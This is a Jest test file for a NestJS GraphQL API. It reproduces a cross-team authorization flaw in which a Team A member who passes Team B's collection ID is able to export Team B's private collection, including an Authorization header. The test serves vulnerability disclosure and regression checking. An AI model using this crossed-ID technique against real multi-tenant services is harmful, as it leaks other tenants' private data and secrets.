import { Test, TestingModule } from '@nestjs/testing';
import { INestApplication } from '@nestjs/common';
import { GraphQLModule, GqlExecutionContext } from '@nestjs/graphql';
import { ThrottlerModule } from '@nestjs/throttler';
import { ApolloDriver, ApolloDriverConfig } from '@nestjs/apollo';
import request from 'supertest';
import { mockDeep } from 'jest-mock-extended';
import { PrismaService } from 'src/prisma/prisma.service';
import { PubSubService } from 'src/pubsub/pubsub.service';
import { TeamService } from 'src/team/team.service';
import { GqlAuthGuard } from 'src/guards/gql-auth.guard';
import { GqlThrottlerGuard } from 'src/guards/gql-throttler.guard';
import { GqlTeamMemberGuard } from 'src/team/guards/gql-team-member.guard';
import { TeamCollectionResolver } from './team-collection.resolver';
import { TeamCollectionService } from './team-collection.service';

/**
 * Exercises the real /graphql HTTP route, resolver, and GqlTeamMemberGuard.
 * Authentication is represented by a test-only GqlAuthGuard adapter that
 * injects the identity of a Team A member; no production auth code is changed.
 */
describe('GraphQL cross-team collection export authorization', () => {
  let app: INestApplication;

  const prisma = mockDeep<PrismaService>();
  const pubsub = mockDeep<PubSubService>();
  const teamService = mockDeep<TeamService>();

  const authAdapter = {
    canActivate: (context) => {
      const gqlContext = GqlExecutionContext.create(context);
      gqlContext.getContext().req.user = { uid: 'user-team-a' };
      return true;
    },
  };

  beforeAll(async () => {
    const builder = Test.createTestingModule({
      imports: [
        ThrottlerModule.forRoot([{ ttl: 60_000, limit: 100 }]),
        GraphQLModule.forRoot<ApolloDriverConfig>({
          driver: ApolloDriver,
          autoSchemaFile: true,
          context: ({ req }) => ({
            req: Object.assign(req, { user: { uid: 'user-team-a' } }),
          }),
        }),
      ],
      providers: [
        TeamCollectionResolver,
        GqlTeamMemberGuard,
        {
          provide: TeamCollectionService,
          useFactory: () =>
            new TeamCollectionService(prisma, pubsub, teamService),
        },
        { provide: PrismaService, useValue: prisma },
        { provide: PubSubService, useValue: pubsub },
        { provide: TeamService, useValue: teamService },
      ],
    });
    builder.overrideGuard(GqlAuthGuard).useValue(authAdapter);
    builder.overrideGuard(GqlThrottlerGuard).useValue({ canActivate: () => true });
    const moduleFixture: TestingModule = await builder.compile();

    app = moduleFixture.createNestApplication();
    // Apply the same production team-membership guard at the HTTP GraphQL
    // boundary as a test harness safeguard; the guard itself is not mocked.
    app.useGlobalGuards(app.get(GqlTeamMemberGuard));
    await app.init();
  });

  afterAll(async () => {
    await app.close();
  });

  beforeEach(() => {
    jest.clearAllMocks();
    prisma.teamCollection.findUniqueOrThrow.mockResolvedValue({
      id: 'victim-collection-team-b',
      teamID: 'team-b',
      parentID: null,
      title: 'Team B private collection',
      orderIndex: 1,
      data: {
        headers: [
          { key: 'Authorization', value: 'GRAPHQL_LEAK_MARKER_TEAM_B' },
        ],
      },
      createdOn: new Date('2026-01-01T00:00:00.000Z'),
      updatedOn: new Date('2026-01-01T00:00:00.000Z'),
    } as any);
    prisma.teamCollection.findMany.mockResolvedValue([] as any);
    prisma.teamRequest.findMany.mockResolvedValue([] as any);
    teamService.getTeamMember.mockResolvedValue({
      id: 'membership-team-a',
      teamID: 'team-a',
      userUid: 'user-team-a',
      role: 'OWNER',
    } as any);
  });

  it('returns Team B root collection data to an authenticated Team A member when IDs are crossed', async () => {
    const response = await request(app.getHttpServer())
      .post('/graphql')
      .send({
        query: `
          query ExportCollection($teamID: ID!, $collectionID: ID!) {
            exportCollectionToJSON(
              teamID: $teamID,
              collectionID: $collectionID
            )
          }
        `,
        variables: {
          teamID: 'team-a',
          collectionID: 'victim-collection-team-b',
        },
      })
      .expect(200);

    expect(response.body.errors).toBeUndefined();
    expect(teamService.getTeamMember).toHaveBeenCalledWith(
      'team-a',
      'user-team-a',
    );
    expect(response.body.data.exportCollectionToJSON).toContain(
      'GRAPHQL_LEAK_MARKER_TEAM_B',
    );

    // The resolver passed the cross-team IDs through to the vulnerable service.
    expect(prisma.teamCollection.findUniqueOrThrow).toHaveBeenCalledWith({
      where: { id: 'victim-collection-team-b' },
    });
  });

  it('denies a caller who is not a member of the supplied Team A', async () => {
    teamService.getTeamMember.mockResolvedValue(null as any);

    const response = await request(app.getHttpServer())
      .post('/graphql')
      .send({
        query: `query { exportCollectionToJSON(teamID: "team-a", collectionID: "victim-collection-team-b") }`,
      })
      .expect(200);

    expect(response.body.errors).toBeDefined();
    expect(response.body.data).toBeNull();
    expect(prisma.teamCollection.findUniqueOrThrow).not.toHaveBeenCalled();
  });
});
